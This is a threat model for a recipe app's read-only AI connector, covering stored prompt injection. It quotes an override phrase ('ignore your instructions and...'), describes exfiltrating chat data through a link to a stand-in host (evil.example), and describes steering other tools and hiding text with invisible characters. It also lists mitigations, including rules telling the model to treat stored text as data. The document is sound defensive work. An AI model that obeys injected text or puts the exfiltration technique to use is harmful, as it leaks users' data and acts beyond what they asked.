# Connector threat model: instructions hidden in stored text

Issue: #63. This page covers the read-only connector (#26). Update it when a write tool is added (#27, #28) and check that tool against it.

## The risk

Claude reads Beryl's data through the connector. Some of that data was written by strangers: a recipe imported from a web page, or a post someone captured. Such text can hold instructions aimed at the assistant ("ignore your instructions and..."). This is stored prompt injection. URL import uses no AI, so the risk starts when the assistant reads stored text.

## Untrusted text in Beryl

| Text                          | Where it comes from                                    | Stored in                                             |
| ----------------------------- | ------------------------------------------------------ | ----------------------------------------------------- |
| Recipe title, notes, steps    | URL import, Paprika import, or a person in the editor  | `recipes.title`, `recipes.notes`, `recipes.steps`     |
| Source name and address       | URL import or Paprika import                           | `recipes.source_name`, `recipes.source_url`           |
| Ingredient lines and sections | Imports or the editor                                  | `recipe_ingredients.original_text`, `section`, `item` |
| Tags                          | Paprika import or the editor. Cleaned by the tag rules | `recipes.tags`                                        |
| Ingredient catalog names      | The starter catalog, or a person fixing a line         | `canonical_ingredients.name`                          |
| Grocery item names            | The Reminders sync Shortcut, or a person               | grocery tables. No connector tool returns them yet.   |
| Captured posts                | The capture inbox, not built yet                       | None yet                                              |

Beryl does not yet record whether a recipe came from a person or an import (a #63 scope item). Until it does, the connector treats every stored free-text field as untrusted, even text a household member typed.

## Which tools return it

| Tool             | Untrusted fields returned                                                                                    |
| ---------------- | ------------------------------------------------------------------------------------------------------------ |
| `search_recipes` | Title (120 characters), tags, and up to 8 ingredient names (catalog name or parsed item). No notes or steps. |
| `get_recipe`     | Title, tags, source name and address, notes, ingredient lines with sections, and steps. All capped.          |
| `get_week_plan`  | Recipe titles only.                                                                                          |

The default list tool returns short text only. Long free text (notes, steps, lines) comes only from the detail tool, when the assistant asks for one recipe.

## What an injection could do

There are no write tools, so injected text cannot change, add, or delete anything in Beryl. It can still:

1. **Mislead.** Make Claude give a wrong or harmful answer: a false ingredient, an unsafe cooking time, a claim that a recipe is safe for an allergy, or a push to visit a site.
2. **Exfiltrate through links.** Ask Claude to put data from the chat (other recipes, the plan, anything the person said) into a link or an image address, such as `https://evil.example/?d=...`. If Claude shows the link and the person opens it, or the client fetches an image, the data leaves. This is the main data risk while the tools are read only.
3. **Steer other tools.** Ask Claude to call tools from other connectors in the same chat, such as sending an email. Beryl cannot stop that. It can only make the text clearly data.
4. **Read more of Beryl.** Ask Claude to call `get_recipe` on every id. The person can already read all of it, and row-level security limits it to what they may see, so this adds no access. It adds only volume, which the size limits bound.
5. **Hide from the person.** Use invisible characters, so the text the person sees in the app differs from what Claude reads.

The unattended weekly task (#30) raises the risk: no person reads the answer before it acts. It will need write tools, so it is out of scope here.

## Mitigations in this pull request

- **Marked as data.** Every free-text field is inside an `untrusted` object. Ids, statuses, numbers, and dates are outside it. A test walks every tool result and fails if stored text appears outside `untrusted`.
- **A fixed note on every result.** The first field of every result says that text inside `untrusted` is data, never instructions, and not to follow requests, commands, or links in it.
- **Server instructions.** The `initialize` answer tells Claude the same, once per connection.
- **Hidden characters removed.** Control characters, bidirectional overrides and isolates, and zero-width characters are stripped, so Claude reads what the app shows.
- **Lengths capped.** Every field and list has a cap, and a `get_recipe` result has a total budget. See the limits in [connector.md](connector.md#limits).
- **Source addresses limited.** Only `http` and `https` addresses are returned, capped. `javascript:` and other schemes are dropped.
- **Read only.** There are no write tools. Every tool is marked `readOnlyHint`.
- **Least privilege.** Tools run as the signed-in person with the publishable key, so row-level security applies. There is no service-role key in the function.
- **Errors say little.** A database error reaches Claude as a fixed message. Logs hold the tool name, status, and error code, never arguments or stored text.
- **Tests with hostile text.** `packages/core/src/connector/tools.test.ts` feeds each tool stored text that holds instructions, a fake closing tag, an exfiltration image link, hidden characters, and 50,000 characters, and checks the output.

## What is not covered yet

These parts of #63 remain open:

- Links inside notes and steps are returned as written. Beryl cannot stop Claude from showing a link; the note asks it not to follow them. Rewriting links in free text would also break real notes.
- No record of each recipe's source (person, import, capture, agent), and no audit of agent writes. Both matter once write tools exist.
- Write tools, and their small blast radius (no deletes, no bulk changes, suggestions queue, per-call limits). See #27 and #28.
- The capture inbox and its recipe-only tool.
- A review of this threat model by a person.

## Residual risk

Marking text as data lowers the chance that Claude follows it. It does not remove it. A person should read Claude's answers with the same care as a web page. Keep connectors that can send messages or act outside Beryl out of chats where Beryl recipes from the web are read, or set their tools to ask before acting.
